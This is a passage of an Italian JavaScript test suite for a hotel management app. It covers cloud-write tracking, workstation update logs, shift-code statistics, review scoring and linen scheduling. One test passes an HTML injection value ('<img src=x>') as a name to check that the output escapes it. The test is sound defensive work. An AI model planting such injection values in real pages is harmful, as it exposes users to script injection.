  localStorage.removeItem(_kvChiaveFallite());
  _kvFallite = {};

  _kvNonRiuscita('qm_piano');
  _kvNonRiuscita('qm_pulData');
  ok('il registro del giorno tiene le chiavi rimaste indietro', _kvSospeseOggi().length, 2);
  ok('e dice di che dato si tratta, non la chiave grezza',
     _kvSospeseOggi().map(function (x) { return x.nome; }).sort().join(' · '),
     'Piano settimanale · Report pulizie');

  // Il caso che ha fatto scoprire tutto: la pagina viene ricaricata, quindi la memoria di
  // sessione e' vuota, e POI la scrittura riesce. Prima di questa correzione la pulizia era
  // legata a _kvFallite e quindi non avveniva mai.
  _kvFallite = {};
  _kvRiuscita('qm_piano');
  ok('una scrittura riuscita spegne l\'avviso anche dopo un ricaricamento', _kvSospeseOggi().length, 1);
  ok('e quello ancora fermo resta l\'altro', _kvSospeseOggi()[0].chiave, 'qm_pulData');
  ok('quella arrivata resta contata a parte, come traccia', _kvRisolteOggi(), 1);

  _kvRiuscita('qm_pulData');
  ok('arrivate tutte, niente piu\' in sospeso', _kvSospeseOggi().length, 0);
  ok('ma la traccia della giornata rimane', _kvRisolteOggi(), 2);

  // Un 401 e' la porta chiusa, non un dato perso: il velo di abilitazione se ne occupa gia'.
  // Contarlo voleva dire che ogni dispositivo nuovo apriva Compass con dei "dati non
  // arrivati" mai esistiti — la spiegazione piu' probabile dei 3 visti sull'iPad.
  ok('un 401 non e\' una scrittura persa', _kvVaSegnalato(401), false);
  ok('un rifiuto qualsiasi invece lo e\'',  _kvVaSegnalato(429), true);
  ok('e nemmeno partita lo e\'',            _kvVaSegnalato(0),   true);

  // Il vecchio formato (un numero nudo) non dice quali chiavi ne' se siano arrivate: non
  // c'e' niente da riportare avanti, e trascinarlo terrebbe acceso un allarme su cui non si
  // puo' fare nulla.
  localStorage.setItem(_kvChiaveFallite(), '7');
  ok('il vecchio contatore non trascina un allarme muto', _kvSospeseOggi().length, 0);

  localStorage.removeItem(_kvChiaveFallite());
  _kvFallite = {};
})();

// ── "Ultimo aggiornamento" deve parlare delle ALTRE postazioni ─────────────
// Con un valore solo, la riga diceva sempre "questo computer, poco fa": e' la postazione che
// si sta usando a firmarla, a ogni salvataggio. Rispondeva quindi a una domanda che non si
// fa nessuno, mentre quella vera e' "e' stato toccato qualcosa da un'altra parte?".
(function () {
  var ora = Date.now(), ORA = 3600000;
  // Casa e' scritta per prima ma e' la piu' vecchia: cosi' l'ordine di inserimento NON
  // coincide con quello di recenza, ed e' l'unico modo perche' il controllo sull'ordine
  // possa fallire davvero se l'ordinamento sparisce.
  var reg = { postazioni: {
    Casa:  { ts: ora - 30 * ORA, dato: 'qm_rcGuests', tocco: false },
    iPad:  { ts: ora,            dato: 'qm_piano',    tocco: true  },
    Hotel: { ts: ora - 2 * ORA,  dato: 'qm_piano',    tocco: true  }
  } };

  var post = _qmLeggiRegistroAgg(JSON.stringify(reg));
  ok('il registro tiene una riga per postazione', Object.keys(post).length, 3);

  var altre = _qmAltrePostazioni(post, 'iPad');
  ok('la propria postazione resta fuori: quella non informa di niente', altre.length, 2);
  ok('e in cima c\'e\' la piu\' recente delle altre', altre[0].nome, 'Hotel');
  ok('poi le altre in ordine',                          altre[1].nome, 'Casa');

  ok('da sola, la propria postazione non ha niente da dire',
     _qmAltrePostazioni({ iPad: ora }, 'iPad').length, 0);

  // Chi non ha mai dato un nome al computer non deve sparire dall'elenco.
  ok('una postazione senza nome resta contata',
     _qmAltrePostazioni({ 'postazione senza nome': { ts: ora } }, 'iPad')[0].nome, 'postazione senza nome');

  // Il punto vero: una finestra lasciata aperta salva lo stesso (rilegge il cloud, ricalcola
  // i dati derivati e li risalva), e la scheda diceva "Casa ha aggiornato" mentre il QM era
  // fuori Napoli. Presidiata e dimenticata vanno distinte, non sommate.
  ok('una postazione senza nessuno davanti si riconosce', altre.filter(function (x) { return x.tocco === false; }).length, 1);
  ok('e non e\' quella dove si stava lavorando',           altre.filter(function (x) { return x.tocco !== false; })[0].nome, 'Hotel');

  // "Aggiornamento" voleva dire anche il cambio di versione di Compass: qui e' sempre stato
  // il salvataggio di un dato, e il dato va nominato.
  ok('il salvataggio dice quale dato e\' stato scritto', _kvNomeDato(altre[0].dato), 'Piano settimanale');

  // tocco assente = generazione precedente del registro: non si sa, e non si scrive come se
  // si sapesse. Resta fra le presidiate, che e' la lettura neutra.
  ok('senza il dato sul tocco non si inventa niente',
     _qmAltrePostazioni({ Hotel: { ts: ora } }, 'iPad')[0].tocco, undefined);

  // Vecchio formato: un solo {ts,dispositivo}. Diventa la prima riga, cosi' chi aveva scritto
  // per ultimo non sparisce e non serve lanciare nessuna migrazione.
  var vecchio = _qmLeggiRegistroAgg(JSON.stringify({ ts: ora - ORA, dispositivo: 'Hotel' }));
  ok('il vecchio formato diventa la prima riga', vecchio.Hotel.ts, ora - ORA);
  // Generazione di mezzo (09/09/2026): una riga per postazione, ma il valore era il solo ts.
  ok('e si legge anche il registro col solo segnatempo',
     (_qmLeggiRegistroAgg(JSON.stringify({ postazioni: { Casa: ora - ORA } })).Casa || {}).ts, ora - ORA);
  ok('una voce senza segnatempo viene scartata',
     Object.keys(_qmLeggiRegistroAgg(JSON.stringify({ postazioni: { Casa: { dato: 'x' } } }))).length, 0);
  ok('e da li\' e\' gia\' un\'altra postazione', _qmAltrePostazioni(vecchio, 'iPad').length, 1);

  ok('registro assente: nessuna riga', Object.keys(_qmLeggiRegistroAgg(null)).length, 0);
  ok('registro illeggibile: nessuna riga', Object.keys(_qmLeggiRegistroAgg('{rotto')).length, 0);

  // "ieri" si costruisce con il calendario, non togliendo 24 ore: lanciata alle 5 del mattino
  // una sottrazione di 30 ore cade due giorni indietro, e il controllo fallirebbe a seconda
  // dell'ora in cui lo si esegue.
  var _ieri = new Date(); _ieri.setDate(_ieri.getDate() - 1); _ieri.setHours(12, 0, 0, 0);
  // La propria riga: il tocco non si dichiara, si misura. Con QM_TOCCO_MS a 10 minuti, una
  // finestra lasciata aperta da ore firma `tocco:false` e la scheda smette di raccontarla
  // come lavoro di qualcuno.
  var _t = _qmUltimoTocco, _tt = _qmToccata;
  _qmUltimoTocco = ora; _qmToccata = true;
  ok('chi sta lavorando firma il salvataggio come presidiato', _qmVoceMia('qm_piano', ora).tocco, true);
  ok('e la riga porta il dato salvato',                        _qmVoceMia('qm_piano', ora).dato, 'qm_piano');
  _qmUltimoTocco = ora - 2 * ORA;
  ok('una finestra dimenticata da due ore firma senza nessuno', _qmVoceMia('qm_rcGuests', ora).tocco, false);
  ok('e un tocco di un minuto fa conta ancora',
     (_qmUltimoTocco = ora - 60000, _qmVoceMia('qm_piano', ora).tocco), true);
  // Una pagina che si e' ricaricata da sola (qmCheckVersione lo fa anche di notte) non ha
  // visto nessuno: l'ora di apertura e' recente, ma nessuno l'ha toccata.
  _qmToccata = false;
  ok('una pagina ricaricata da sola non si spaccia per presidiata',
     _qmVoceMia('qm_piano', ora).tocco, false);
  _qmUltimoTocco = _t; _qmToccata = _tt;

  ok('la data recente si scrive "oggi alle"', /^oggi alle \d\d:\d\d$/.test(_qmQuandoAgg(ora)), true);
  ok('quella di ieri si scrive "ieri alle"',  _qmQuandoAgg(_ieri.getTime()), 'ieri alle 12:00');
})();
  kvSetSeDiverso = _kv;
  if (_ls === null) localStorage.removeItem('qm_hk_soul'); else localStorage.setItem('qm_hk_soul', _ls);
})();

// 01/01/2027: 697 scritture in un giorno di festa. Ogni apertura di Compass riscriveva identici i
// dati che si rifà da solo, e ogni app Breakfast aperta riscriveva l'archivio ogni 10 minuti.
(function () {
  sez('Scritture inutili: i dati rifatti da soli non si riscrivono uguali (01/01/2027)');
  var vG = kvGet, vS = kvSet, scritte = [], cloud = 'A', K = 'qm_prova_diverso';
  var f = eval('(' + String(kvSetSeDiverso).replace(/\basync /, '').replace(/\bawait /g, '') + ')');
  kvGet = function () { return cloud; };
  kvSet = function (k, v) { scritte.push(v); _kvUltimo[k] = v; return true; };
  delete _kvUltimo[K];
  f(K, 'A'); ok('identico al cloud: non si scrive', scritte.join(), '');
  f(K, 'B'); ok('diverso dal cloud: si scrive', scritte.join(), 'B');
  f(K, 'A'); ok('tornato al valore di prima: si scrive, il cloud letto può essere vecchio', scritte.join(), 'B,A');
  delete _kvUltimo[K]; cloud = null; scritte = [];
  f(K, 'A'); ok('cloud che non risponde: si scrive', scritte.join(), 'A');
  kvGet = vG; kvSet = vS; delete _kvUltimo[K]; delete _kvSeDiversoGiro[K];
  ok('le registration card passano di lì', /kvSetSeDiverso\('qm_rcGuests'/.test(String(rcRenderCards)), true);
  ok('lo snapshot colazioni pure, tutte e tre le chiavi', (String(bkfRoomInfoPersist).match(/kvSetSeDiverso\(/g) || []).length, 3);
  ok('aprire Compass non firma «Registration card»', QM_AGG_DERIVATE.has('qm_rcGuests'), true);
  ok('registro uguale in altro ordine: non si riscrive', _qmStessoDato({ a: 1, b: { x: 2 } }, { b: { x: 2 }, a: 1 }), true);
  ok('registro diverso: si riscrive', _qmStessoDato({ a: 1 }, { a: 2 }), false);
  ok('l\'ordine di un elenco conta', _qmStessoDato([1, 2], [2, 1]), false);
  // Chi ha scritto oggi: il conto del Worker e la tabella
  var G = '2027-01-02', m1 = kvContaNuovo(null, null, G, 'Casa', 5), m2 = kvContaNuovo(m1, null, G, 'App Breakfast', 6);
  ok('conto: seconda scrittura del giorno', JSON.stringify(m2), '{"g":"2027-01-02","n":2,"t":6,"c":{"Casa":1,"App Breakfast":1}}');
  ok('conto: giorno nuovo, si riparte', kvContaNuovo(m2, null, '2027-01-03', 'Casa', 7).n, 1);
  ok('conto: lettura indietro, vale la memoria', kvContaNuovo(m1, m2, G, 'Casa', 7).n, 3);
  var mm = null; for (var i = 0; i < 40; i++) mm = kvContaNuovo(mm, null, G, 'Postazione dal nome molto lungo ' + i + 'x'.repeat(i), 1);
  for (i = 0; i < 9; i++) mm = kvContaNuovo(mm, null, G, i + ' nome', 1);
  ok('conto: sta nei 1.024 byte dei metadata', JSON.stringify(mm).length < 400 && Object.keys(mm.c).length <= 7 && mm.n === 49, true);
  var messo = null, finto = function (gm) { return { QM_STORAGE: { getWithMetadata: gm, put: function (k, v, o) { messo = [k, v, o]; } } }; };
  var put = eval('(' + String(kvPut).replace(/\basync /, '').replace(/\bawait /g, '') + ')');
  put(finto(function () { return { metadata: null }; }), 'qm_x', 'v', 'Casa', { expirationTtl: 9 });
  ok('kvPut: scrive valore, scadenza e conto', messo[1] + messo[2].expirationTtl + messo[2].metadata.n, 'v91');
  put(finto(function () { throw new Error('x'); }), 'qm_y', 'v', 'Casa');
  ok('kvPut: se il conto non riesce si scrive lo stesso', messo[0] + messo[1], 'qm_yv');
  ok('Worker: ogni salvataggio passa dal conto', /kvPut\(env, body\.key, body\.value, body\.da\)/.test(String(_workerFetch.fetch)), true);
  ok('il codice della Galleria non legge l\'elenco', permessoGalleria('/kv/scritture', 'bg_x'), false);
  var ht = _sisScrittureHtml([{ k: 'qm_piano', n: 3, t: 1, c: { '<img src=x>': 3 } }, { k: 'qm_bkf_room_info', n: 4, t: 1, c: { Casa: 4 } }, { k: 'qm_bkf_room_info_date', n: 2, t: 1, c: { Casa: 2 } }], 100);
  ok('elenco: dati con lo stesso nome sommati, il più scritto prima', /Colazioni per camera<\/b>[^]*Casa 6[^]*<b>6<\/b>[^]*Piano settimanale/.test(ht), true);
  ok('elenco: i nomi dal cloud non diventano codice', /<img/.test(ht), false);
  ok('elenco: dice quante non si conoscono', /altre 91 scritture/.test(ht), true);
  // app Breakfast: la vera funzione della pagina, con dati inventati
  var pag = leggi('breakfast.html'), pezzo = function (n) { return (pag.match(new RegExp('function ' + n + '\\([\\s\\S]*?\\n\\}')) || [''])[0]; };
  var prova = new Function('hist', 'bkfData', 'var _bkfHistory=hist;function _bkfOggiKey(){return "' + bkfHistOggi() + '";}function _bkfChiaveGiorno(d){return d.k;}' + pezzo('bkfAggiornaHistoryInMemoria') + ';bkfAggiornaHistoryInMemoria();return _bkfHistory;');
  var g = bkfHistOggi(), h = {}; h[g] = { bb: 30, ro: 4, ts: 1 };
  ok('Breakfast: stessi numeri, resta l\'orario', prova(h, [{ k: g, adulti: 28, bambini: 2, noCol: 4 }])[g].ts, 1);
  ok('Breakfast: numeri cambiati, si aggiorna', prova(h, [{ k: g, adulti: 29, bambini: 2, noCol: 4 }])[g].bb, 31);
  var ug = eval('(' + pezzo('_bkfHistUguale') + ')');
  ok('Breakfast: stesso archivio in altro ordine', ug('{"a":{"bb":1,"ro":2,"ts":5},"b":{"bb":3,"ro":0}}', '{"b":{"bb":3,"ro":0},"a":{"bb":1,"ro":2,"ts":9}}'), true);
  ok('Breakfast: archivio diverso o non letto', [ug('{"a":{"bb":1,"ro":2}}', '{"a":{"bb":2,"ro":2}}'), ug('{}', null)].join(), 'false,false');
  ok('Breakfast: uguale al cloud non si scrive', /_historyFromKV&&!_bkfHistUguale\(json,_bkfHistCloud\)\)qmKvSet/.test(pag), true);
})();

sez('Statistiche turni ricevimento');
// I codici sono scritti a mano e hanno varianti: senza normalizzazione ci si ritrova venti
// categorie da una occorrenza sola, e i totali non dicono niente.
ok('R e\' riposo',                    turniNormalizza('R').tipo, 'riposo');
ok('anche il riposo richiesto',       turniNormalizza('R RICHIESTO').tipo, 'riposo');
ok('anche il recupero con la data',   turniNormalizza('R RECUPERO 19/08').tipo, 'riposo');
ok('P (EX R) resta una P',            turniNormalizza('P (EX R)').tipo, 'p');
ok('ma segnala il riposo saltato',    turniNormalizza('P (EX R)').exR, true);
ok('AG e\' Galleria di mattina',      turniNormalizza('ag').sede + '/' + turniNormalizza('ag').fascia, 'galleria/mattina');
ok('CC e\' SoulArt di pomeriggio',    turniNormalizza('CC').sede + '/' + turniNormalizza('CC').fascia, 'soulart/pomeriggio');
ok('NG e\' una notte in Galleria',    turniNormalizza('NG').fascia, 'notte');
ok('la casella vuota non conta',      turniNormalizza(''), null);
ok('il trattino non conta',           turniNormalizza('-'), null);
ok('un codice sconosciuto e\' "altro"', turniNormalizza('9-14').tipo, 'altro');
// Una nota fra parentesi non fa un turno diverso: 'AC (CALL)' comparve nel turno del
// 31/08 e finiva fra i codici non riconosciuti, cioe' fuori da tutti i conteggi di Perez.
ok('AC (CALL) resta un AC',           turniNormalizza('AC (CALL)').codice, 'AC');
ok('e va nella sua fascia',           turniNormalizza('AC (CALL)').sede + '/' + turniNormalizza('AC (CALL)').fascia,
                                      turniNormalizza('AC').sede + '/' + turniNormalizza('AC').fascia);
ok('la nota non cancella (EX R)',     turniNormalizza('P (EX R) (CALL)').tipo + '/' + turniNormalizza('P (EX R) (CALL)').exR, 'p/true');
ok('un codice ignoto resta ignoto',   turniNormalizza('9-14 (CALL)').tipo, 'altro');
// Intermedi, dal turno reale del 24-30/08. L'orario NON identifica la struttura: 10/18
// compare sia come CAR sia come GALL, quindi si guarda solo la sigla della sede.
ok('INT CAR e\' un intermedio a SoulArt',
   turniNormalizza('INT CAR 9/17').sede + '/' + turniNormalizza('INT CAR 9/17').fascia, 'soulart/intermedio');
ok('lo stesso con un altro orario',   turniNormalizza('INT CAR 10/18').sede, 'soulart');
ok('INT GALL e\' un intermedio all\'Art Resort',
   turniNormalizza('INT GALL 10/18').sede + '/' + turniNormalizza('INT GALL 10/18').fascia, 'galleria/intermedio');
ok('un intermedio senza orario regge lo stesso', turniNormalizza('INT GALL').sede, 'galleria');
// Riposo nelle forme usate dagli altri reparti, se un giorno comparissero al ricevimento.
ok('RIPOSO RICHIESTO e\' riposo',     turniNormalizza('RIPOSO RICHIESTO').tipo, 'riposo');
ok('RECUPERO RIPOSO e\' riposo',      turniNormalizza('RECUPERO RIPOSO').tipo, 'riposo');
ok('R RECUPERO con la data e\' riposo', turniNormalizza('R RECUPERO 23/08').tipo, 'riposo');
// Varianti del ricevimento (31/10/2026): finivano fra i codici non riconosciuti.
ok('AC RICHIESTO e\' una mattina',     turniNormalizza('AC RICHIESTO').fascia + '/' + turniNormalizza('AC RICHIESTO').sede, 'mattina/soulart');
ok('FERIE RICHIESTE sono ferie',       turniNormalizza('FERIE RICHIESTE').tipo, 'ferie');
ok('REC RIP e\' riposo',               turniNormalizza('REC RIP').tipo, 'riposo');
ok('GALL/CAR 12-20 e\' un intermedio', turniNormalizza('GALL/CAR 12-20').fascia, 'intermedio');
ok('e conta con l\'Art Resort',        turniNormalizza('GALL/CAR 12-20').sede, 'galleria');
ok('INT GALL 10/18 con un carattere invisibile', turniNormalizza('INT\u200B GALL 10/18').sede, 'galleria');
ok('INT. GALL 10/18 e\' intermedio Galleria', turniNormalizza('INT. GALL 10/18').sede + '/' + turniNormalizza('INT. GALL 10/18').fascia, 'galleria/intermedio');
ok('INTGALL 10/18 pure',               turniNormalizza('INTGALL 10/18').sede, 'galleria');
{ const _st = turniStatistiche({ '2026-10-26': { al: '2026-11-01', giorni: [
    { data: '2026-10-26', shifts: { 'Rossi T.': 'GALL/CAR 12-20' } },
    { data: '2026-10-27', shifts: { 'Rossi T.': 'AC RICHIESTO' } },
    { data: '2026-10-28', shifts: { 'Rossi T.': 'REC RIP' } },
    { data: '2026-10-29', shifts: { 'Rossi T.': 'FERIE RICHIESTE' } } ] } }, ['Rossi T.']);
  const _p = _st.per['Rossi T.'];
  ok('statistiche: intermedi/mattine/riposi/ferie', [_p.intermedi, _p.mattina, _p.riposi, _p.ferie].join(','), '1,1,1,1');
  ok('GALL/CAR va all\'Art Resort', _p.soulart + '/' + _p.galleria, '1/1');
  ok('nessun codice ignoto', _st.ignoti.length, 0); }
ok('Abdelrahim e\' un notturno', TURNI_NOTTURNI.indexOf('Abdelrahim A.') >= 0, true);
ok('Iannario resta nel ricevimento (archivio)', DEPTS.fo.members.indexOf('Iannario R.') >= 0, true);
ok('Iannario e\' segnato come uscito', !!STAFF_CESSATI['Iannario R.'], true);
ok('chi e\' uscito chiude la tabella, dopo i notturni',
   turniOrdina(['Iannario R.', 'Grieco V.', 'Abdelrahim A.', 'Perez L.', 'Presta P.']).join('|'),
   'Presta P.|Perez L.|Abdelrahim A.|Grieco V.|Iannario R.');
if (typeof IS_REST === 'function') {
  ok('AC RICHIESTO non e\' un riposo nel turno', IS_REST('AC RICHIESTO'), false);
  ok('REC RIP e\' un riposo nel turno', IS_REST('REC RIP'), true);
}

// 17/08/2026 e' un lunedi', quindi il 23 e' domenica: il riposo di domenica va distinto.
var _arch = { '2026-08-17': { dal:'2026-08-17', al:'2026-08-23', giorni: [
  { data:'2026-08-17', shifts:{ 'Presta P.':'AC', 'Perez L.':'R',   'Nacci M.':'SOUL' } },
  { data:'2026-08-18', shifts:{ 'Presta P.':'CG', 'Perez L.':'NG' } },
  { data:'2026-08-23', shifts:{ 'Presta P.':'R',  'Perez L.':'R'  } },
  { data:'2026-08-19', shifts:{ 'Presta P.':'FERIE', 'Perez L.':'P (EX R)' } }
] } };
var _sf = turniStatistiche(_arch, ['Presta P.','Perez L.']);
ok('una settimana in archivio',       _sf.settimane, 1);
ok('riposi di Perez',                 _sf.per['Perez L.'].riposi, 2);
ok('di cui di domenica',              _sf.per['Perez L.'].riposiDomenica, 1);
ok('il riposo del lunedi\' non e\' domenica', _sf.per['Presta P.'].riposiDomenica, 1);
ok('mattina di Presta',               _sf.per['Presta P.'].mattina, 1);
ok('pomeriggio di Presta',            _sf.per['Presta P.'].pomeriggio, 1);
ok('Galleria di Presta (CG, senza notti)', _sf.per['Presta P.'].galleria, 1);
ok('SoulArt di Presta (AC)',          _sf.per['Presta P.'].soulart, 1);
ok('la notte non entra nella sede',   _sf.per['Perez L.'].galleria, 0);
// Un intermedio non e' ne' mattina ne' pomeriggio, ma e' lavoro in quella sede: deve
// contarsi nella colonna Intermedi E nel totale della struttura.
var _int = turniStatistiche({ '2026-08-24': { dal:'2026-08-24', al:'2026-08-24', giorni:[
  { data:'2026-08-24', shifts:{ 'Raucci A.':'INT CAR 10/18', 'Ruggiero B.':'INT GALL 10/18' } }
] } }, ['Raucci A.','Ruggiero B.']);
ok('intermedio contato',              _int.per['Raucci A.'].intermedi, 1);
ok('e attribuito a SoulArt',          _int.per['Raucci A.'].soulart, 1);
ok('non finisce fra le mattine',      _int.per['Raucci A.'].mattina, 0);
ok('INT GALL va all\'Art Resort',     _int.per['Ruggiero B.'].galleria, 1);

// Un codice mai visto non deve sparire in silenzio: va detto QUALE, chi lo ha e quante
// volte. Sapere che "ci sono 3 codici sconosciuti" non serve a nessuno.
var _ign = turniStatistiche({ '2026-08-24': { dal:'2026-08-24', al:'2026-08-25', giorni:[
  { data:'2026-08-24', shifts:{ 'Perez L.':'INT BOU 9/17', 'Raucci A.':'AC' } },
  { data:'2026-08-25', shifts:{ 'Perez L.':'int bou 9/17' } }
] } }, ['Perez L.','Raucci A.']);
ok('il codice ignoto viene riportato', _ign.ignoti.length, 1);
ok('con il testo esatto',              _ign.ignoti[0].codice, 'INT BOU 9/17');
ok('quante volte compare',             _ign.ignoti[0].volte, 2);
ok('maiuscole e minuscole non lo sdoppiano', _ign.ignoti.length, 1);
ok('e di chi e\'',                     _ign.ignoti[0].chi.join(','), 'Perez L.');
ok('non finisce in nessun conteggio',  _ign.per['Perez L.'].mattina + _ign.per['Perez L.'].soulart, 0);
ok('i codici buoni non ci finiscono',  _ign.per['Raucci A.'].mattina, 1);

// Ricaricare la stessa settimana: vince la versione archiviata piu' di recente, non la
// locale. Il turno cambia piu' volte in settimana e si ricarica ogni volta.
var _vecchia = { '2026-08-24': { ts: 100, giorni: [{ data:'2026-08-24', shifts:{ 'Perez L.':'R' } }] } };
var _nuova   = { '2026-08-24': { ts: 200, giorni: [{ data:'2026-08-24', shifts:{ 'Perez L.':'AC' } }] } };
ok('la variazione piu\' recente vince',
   turniFondiArchivi(_vecchia, _nuova)['2026-08-24'].giorni[0].shifts['Perez L.'], 'AC');
ok('e non torna indietro nel verso opposto',
   turniFondiArchivi(_nuova, _vecchia)['2026-08-24'].giorni[0].shifts['Perez L.'], 'AC');
ok('settimane diverse si sommano',
   Object.keys(turniFondiArchivi(_vecchia, { '2026-08-31': { ts: 1, giorni: [] } })).length, 2);
ok('ma si conta come notte',          _sf.per['Perez L.'].notti, 1);
ok('e si sa in quale sede',           _sf.per['Perez L.'].nottiG, 1);
ok('ferie contate',                   _sf.per['Presta P.'].ferie, 1);
ok('riposo poi lavorato segnalato',   _sf.per['Perez L.'].riposiLavorati, 1);
// L'housekeeping non deve entrare: ha codici suoi e i totali diventerebbero senza senso.
ok('chi non e\' del ricevimento resta fuori', _sf.per['Nacci M.'] === undefined, true);

// Ordine della tabella: i due riferimenti in cima, i notturni in fondo, il resto in mezzo
// in ordine alfabetico. I notturni sono un elenco esplicito e non una deduzione dai dati:
// nella settimana 17-23/08 Vatiero aveva solo notti perche' copriva un'emergenza, e una
// regola automatica lo avrebbe spostato in fondo per sempre.
var _ord = turniOrdina(['Perez L.', "D'Andrea F.", 'Presta P.', 'Barbosa D.', 'Iannario R.', 'Maddaloni M.', 'Vatiero R.', 'Grieco V.']);
ok('Maddaloni primo',        _ord[0], 'Maddaloni M.');
ok('Presta secondo',         _ord[1], 'Presta P.');
ok('poi in ordine alfabetico', _ord.slice(2, 5).join(','), 'Barbosa D.,Perez L.,Vatiero R.');
ok('i notturni in fondo',    _ord.slice(5).join(','), "D'Andrea F.,Grieco V.,Iannario R.");
ok('Vatiero non e\' un notturno', TURNI_NOTTURNI.indexOf('Vatiero R.'), -1);
// Grieco e' un notturno che fa una o due CC a settimana: deve stare in fondo con gli
// altri notturni, ma i suoi pomeriggi non devono sparire dalla tabella.
ok('Grieco e\' fra i notturni', TURNI_NOTTURNI.indexOf('Grieco V.') >= 0, true);
var _gr = turniStatistiche({ '2026-08-24': { ts:1, dal:'2026-08-24', al:'2026-08-25', giorni:[
  { data:'2026-08-24', shifts:{ 'Grieco V.':'NC' } },
  { data:'2026-08-25', shifts:{ 'Grieco V.':'CC' } }
] } }, ['Grieco V.']);
ok('le sue notti si contano',   _gr.per['Grieco V.'].notti, 1);
ok('e sono a SoulArt',          _gr.per['Grieco V.'].nottiC, 1);
ok('il suo pomeriggio si vede', _gr.per['Grieco V.'].pomeriggio, 1);
// Vatiero non e' un notturno ma copre le notti in emergenza: se la tabella non ha una
// colonna Notti, quelle notti non compaiono da nessuna parte — non fra mattine e
// pomeriggi, e nemmeno nei totali di sede, da cui le notti sono escluse. La sua riga lo
// farebbe sembrare uno che ha lavorato molto meno del vero.
var _va = turniStatistiche({ '2026-08-24': { ts:1, dal:'2026-08-24', al:'2026-08-25', giorni:[
  { data:'2026-08-24', shifts:{ 'Vatiero R.':'NC' } },
  { data:'2026-08-25', shifts:{ 'Vatiero R.':'NC' } }
] } }, ['Vatiero R.']);
ok('le notti di chi notturno non e\' si contano', _va.per['Vatiero R.'].notti, 2);
ok('e si sa dove le ha fatte',                    _va.per['Vatiero R.'].nottiC, 2);
ok('non finiscono fra i pomeriggi',               _va.per['Vatiero R.'].pomeriggio, 0);
ok('ne\' nel totale di sede',                     _va.per['Vatiero R.'].soulart, 0);
ok('la colonna Notti esiste nella tabella',       /th\('Notti'\)/.test(String(turniRenderStats)), true);
// Presta lavora solo al SoulArt: le colonne di sede restano vuote, perche' un
// "SoulArt 1 · Art Resort 0" sembrerebbe uno squilibrio da correggere invece che la norma.
ok('Presta ha una sede sola',        TURNI_SEDE_UNICA.indexOf('Presta P.') >= 0, true);
ok('anche Maddaloni ha una sede sola', TURNI_SEDE_UNICA.indexOf('Maddaloni M.') >= 0, true);
ok('gli altri no',                   TURNI_SEDE_UNICA.indexOf('Perez L.'), -1);
// Va detto da quando si conta: senza, un "3 domeniche" non si sa se e' su un mese o un anno.
ok('la tabella dichiara da quando conta', /conteggio dal /.test(String(turniRenderStats)), true);
// Le colonne di sede (Galleria/Carità) tornano il 21/11/2026 (QM): erano state tolte per errore.
ok('la tabella lascia vuote le sue sedi', /sedeUnica\?vuota/.test(String(turniRenderStats)), true);
ok('NG resta Art Resort',       turniNormalizza('NG').sede, 'galleria');
ok('NC resta SoulArt',          turniNormalizza('NC').sede, 'soulart');
ok('chi manca non viene inventato', turniOrdina(['Perez L.']).join(','), 'Perez L.');

sez('Punteggio Booking: la finestra e\' un parametro, non una certezza');
// Il modello teneva fissa la finestra a 36 mesi e faceva variare solo l'emivita: quando il
// punteggio reale non rientrava, l'unica spiegazione offerta era "il CSV e' incompleto".
// Sul Principe (23/08/2026) il CSV era completo — era la finestra a essere troppo lunga.
var GG = 86400000, ORA = new Date('2026-08-23T12:00:00Z').getTime();
function _rec(giorniFa, voto) { return { _dateTs: ORA - giorniFa * GG, _score: voto }; }
var _set = [_rec(10, 10), _rec(20, 10), _rec(700, 4), _rec(800, 4)];
ok('finestra piena: entrano tutte',
   punteggioBooking(_set, REV_PESI_ANNI, ORA, 1095).nInFinestra, 4);
ok('finestra corta: le vecchie restano fuori',
   punteggioBooking(_set, REV_PESI_ANNI, ORA, 365).nInFinestra, 2);
ok('e il punteggio cambia di conseguenza',
   Math.round(punteggioBooking(_set, REV_PESI_ANNI, ORA, 365).score * 100) / 100, 10);
ok('fuori finestra non pesa nemmeno un poco',
   punteggioBooking([_rec(2000, 1)], REV_PESI_ANNI, ORA, 1095).score, null);
// La finestra NON e' un parametro: l'01/09/2026 e' stato confermato che Booking toglie le
// recensioni dopo 36 mesi. La calibraFinestra() che l'accorciava e' stata rimossa —
// accorciarla non spiegava il punteggio, lo fabbricava guardando meno recensioni.
ok('la finestra resta di 36 mesi', REV_FINESTRA_GG, 1095);
ok('nessuna scorciatoia sulla finestra', typeof calibraFinestra === 'undefined', true);
ok('e nessuna finestra per struttura',   typeof revFinestra === 'undefined', true);

sez('Calibrazione recensioni: i registri si fondono, non si sostituiscono');
// Il 23/08/2026 le osservazioni di TUTTE le strutture sono sparite: il salvataggio
// riscriveva nel cloud il registro della postazione senza guardare cosa c'era gia'.
// Sono la materia prima della calibrazione: perderle significa ricominciare da zero.
var _casa   = { sa:{ osservazioni:[{ts:100,display:8.9},{ts:200,display:8.8}] } };
var _hotel  = { sa:{ osservazioni:[{ts:300,display:8.9}] },
                pr:{ osservazioni:[{ts:400,display:6.6}] } };
var _fuso = revCalibFondi(_casa,_hotel);
ok('nessuna osservazione persa',        _fuso.sa.osservazioni.length, 3);
ok('restano in ordine di tempo',        _fuso.sa.osservazioni.map(function(o){return o.ts;}).join(','), '100,200,300');
ok('una struttura nuova entra',         _fuso.pr.osservazioni.length, 1);
ok('la stessa lettura non si duplica',  revCalibFondi(_casa,_casa).sa.osservazioni.length, 2);
// La cancellazione deve reggere alla fusione, altrimenti l'osservazione tolta riappare
// dall'altra postazione e non si riesce piu' a eliminarla.
var _conLapide = { sa:{ osservazioni:[{ts:100,display:8.9}], rimosse:[200] } };
ok('una cancellata non torna indietro',  revCalibFondi(_casa,_conLapide).sa.osservazioni.length, 1);
ok('la lapide viene conservata',         revCalibFondi(_casa,_conLapide).sa.rimosse.join(','), '200');
ok('fondere con il vuoto non distrugge', revCalibFondi({},_casa).sa.osservazioni.length, 2);
ok('e nemmeno nel verso opposto',        revCalibFondi(_casa,{}).sa.osservazioni.length, 2);

sez('Biancheria: vigilia del ritiro (quando si stampa la distinta)');
// La distinta va preparata il POMERIGGIO PRIMA: la mattina del ritiro, alle 8, la
// reception e' nel pieno dei check-out e non la stampa nessuno — i dati si perdevano
// cosi'. I giorni di preparazione sono quindi lunedi', mercoledi' e venerdi'.
// I numeri sono gia' definitivi: il giro del martedi' ritira sabato/domenica/lunedi',
// tutti giorni chiusi entro lunedi' pomeriggio.
function _gg(y, m, d) { return new Date(y, m - 1, d); }
ok('lunedi\' e\' vigilia (ritiro martedi\')',   _biaVigiliaGiro(_gg(2026, 8, 24)), true);
